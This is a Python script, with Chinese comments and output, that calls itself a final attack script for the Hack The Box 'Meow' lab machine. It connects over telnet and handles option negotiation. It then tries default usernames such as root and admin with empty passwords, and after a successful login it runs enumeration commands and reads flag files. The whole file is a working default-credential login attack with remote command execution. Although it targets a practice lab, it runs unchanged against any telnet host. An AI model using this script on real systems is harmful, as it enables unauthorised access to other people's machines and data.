#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
HTB Meow 最终攻击脚本
处理高延迟网络环境
"""

import socket
import time
import sys

# Telnet命令
IAC  = bytes([255])  # Interpret As Command
DONT = bytes([254])
DO   = bytes([253])
WONT = bytes([252])
WILL = bytes([251])

def handle_telnet_negotiation(sock, timeout=5):
    """处理Telnet协商 - 改进版"""
    sock.setblocking(False)
    
    # 等待更长时间以适应高延迟
    time.sleep(2)
    
    all_data = b''
    try:
        # 多次尝试接收数据
        for _ in range(10):
            try:
                data = sock.recv(4096)
                if data:
                    all_data += data
                    print(f"  [+] 接收到 {len(data)} 字节")
            except BlockingIOError:
                pass
            time.sleep(0.3)
        
        # 处理IAC命令
        response = b''
        i = 0
        while i < len(all_data):
            if all_data[i:i+1] == IAC:
                if i+2 < len(all_data):
                    cmd = all_data[i+1:i+2]
                    opt = all_data[i+2:i+3]
                    if cmd == DO or cmd == DONT:
                        response += IAC + WONT + opt
                    i += 3
                else:
                    i += 1
            else:
                i += 1
        
        if response:
            sock.send(response)
            print(f"  [+] 发送协商响应: {len(response)} 字节")
        
        sock.setblocking(True)
        return all_data
        
    except Exception as e:
        print(f"  [-] 协商错误: {e}")
        sock.setblocking(True)
        return all_data

def telnet_login(host, port, username, password="", timeout=30):
    """Telnet登录 - 高延迟优化版"""
    print(f"\n[*] 尝试登录: {username}:{password if password else '(空密码)'}")
    print("=" * 60)
    
    sock = None
    try:
        # 创建socket
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        
        # 连接
        print(f"[*] 连接到 {host}:{port}...")
        start_time = time.time()
        sock.connect((host, port))
        connect_time = time.time() - start_time
        print(f"[+] 连接成功! (耗时: {connect_time:.2f}秒)")
        
        # 处理Telnet协商
        print("[*] 处理Telnet协商...")
        welcome = handle_telnet_negotiation(sock, timeout=10)
        
        if welcome:
            welcome_text = welcome.decode('utf-8', errors='ignore')
            print(f"[+] 欢迎信息:\n{welcome_text[:300]}")
        else:
            print("[-] 未收到欢迎信息")
        
        # 等待login提示
        print("[*] 等待登录提示...")
        time.sleep(2)
        
        sock.setblocking(False)
        more_data = b''
        for _ in range(10):
            try:
                chunk = sock.recv(4096)
                if chunk:
                    more_data += chunk
            except BlockingIOError:
                pass
            time.sleep(0.3)
        sock.setblocking(True)
        
        if more_data:
            prompt_text = more_data.decode('utf-8', errors='ignore')
            print(f"[+] 提示信息: {prompt_text[:100]}")
        
        # 发送用户名
        print(f"[*] 发送用户名: {username}")
        sock.send(username.encode() + b'\r\n')
        time.sleep(2)
        
        # 读取密码提示
        print("[*] 等待密码提示...")
        sock.setblocking(False)
        pwd_prompt = b''
        for _ in range(10):
            try:
                chunk = sock.recv(4096)
                if chunk:
                    pwd_prompt += chunk
            except BlockingIOError:
                pass
            time.sleep(0.3)
        sock.setblocking(True)
        
        if pwd_prompt:
            pwd_text = pwd_prompt.decode('utf-8', errors='ignore')
            print(f"[+] 密码提示: {pwd_text[:100]}")
        
        # 发送密码
        print(f"[*] 发送密码: {'(空)' if not password else password}")
        sock.send(password.encode() + b'\r\n')
        time.sleep(3)
        
        # 读取响应
        print("[*] 等待登录响应...")
        sock.setblocking(False)
        response = b''
        for _ in range(15):
            try:
                chunk = sock.recv(8192)
                if chunk:
                    response += chunk
            except BlockingIOError:
                pass
            time.sleep(0.3)
        sock.setblocking(True)
        
        if response:
            response_text = response.decode('utf-8', errors='ignore')
            print(f"[+] 登录响应:\n{response_text[:500]}")
            
            # 检查成功标志
            success_indicators = [
                '$', '#', 'welcome', 'Welcome', 'WELCOME',
                'meow', 'root@', 'Last login', 'Ubuntu'
            ]
            
            for indicator in success_indicators:
                if indicator in response_text:
                    print(f"\n{'='*60}")
                    print(f"[+] 登录成功! 检测到: '{indicator}'")
                    print(f"{'='*60}\n")
                    return True, sock
        else:
            print("[-] 未收到登录响应")
        
        sock.close()
        return False, None
        
    except socket.timeout:
        print(f"[-] 连接超时 (>{timeout}秒)")
        if sock:
            sock.close()
        return False, None
    except Exception as e:
        print(f"[-] 错误: {e}")
        if sock:
            sock.close()
        return False, None

def execute_commands(sock, commands):
    """执行命令列表"""
    print("\n" + "=" * 60)
    print("执行命令")
    print("=" * 60 + "\n")
    
    for cmd in commands:
        print(f"$ {cmd}")
        print("-" * 60)
        
        try:
            sock.send(cmd.encode() + b'\r\n')
            time.sleep(2)
            
            sock.setblocking(False)
            output = b''
            for _ in range(15):
                try:
                    chunk = sock.recv(8192)
                    if chunk:
                        output += chunk
                except BlockingIOError:
                    pass
                time.sleep(0.2)
            sock.setblocking(True)
            
            if output:
                output_text = output.decode('utf-8', errors='ignore')
                print(output_text)
            else:
                print("(无输出)")
                
        except Exception as e:
            print(f"错误: {e}")
        
        print()

def main():
    host = "10.129.98.72"
    port = 23
    
    print("=" * 60)
    print("HTB Meow 最终攻击")
    print("=" * 60)
    print(f"目标: {host}:{port}")
    print(f"时间: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    print("=" * 60)
    
    # 尝试的用户名列表
    usernames = [
        "root",      # 最可能
        "admin",
        "meow",
        "user",
        "guest",
        "administrator"
    ]
    
    for username in usernames:
        success, sock = telnet_login(host, port, username, "", timeout=30)
        
        if success:
            # 执行命令获取flag
            commands = [
                "whoami",
                "id",
                "pwd",
                "ls -la",
                "cat flag.txt",
                "cat /root/flag.txt",
                "find / -name 'flag.txt' 2>/dev/null",
                "find /root -name '*.txt' 2>/dev/null",
                "cat ~/flag.txt"
            ]
            
            execute_commands(sock, commands)
            
            print("\n" + "=" * 60)
            print("[+] 攻击完成!")
            print("=" * 60)
            
            sock.close()
            return True
        
        print(f"[-] 用户名 '{username}' 登录失败\n")
        time.sleep(1)
    
    print("\n" + "=" * 60)
    print("[-] 所有尝试都失败了")
    print("=" * 60)
    print("\n建议:")
    print("1. 检查HTB机器状态（可能需要重启）")
    print("2. 检查OpenVPN连接")
    print("3. 尝试手动telnet: telnet 10.129.98.72 23")
    print("4. 查看文档: backend/MANUAL_ATTACK_GUIDE.md")
    
    return False

if __name__ == "__main__":
    try:
        success = main()
        sys.exit(0 if success else 1)
    except KeyboardInterrupt:
        print("\n\n[*] 攻击被中断")
        sys.exit(1)
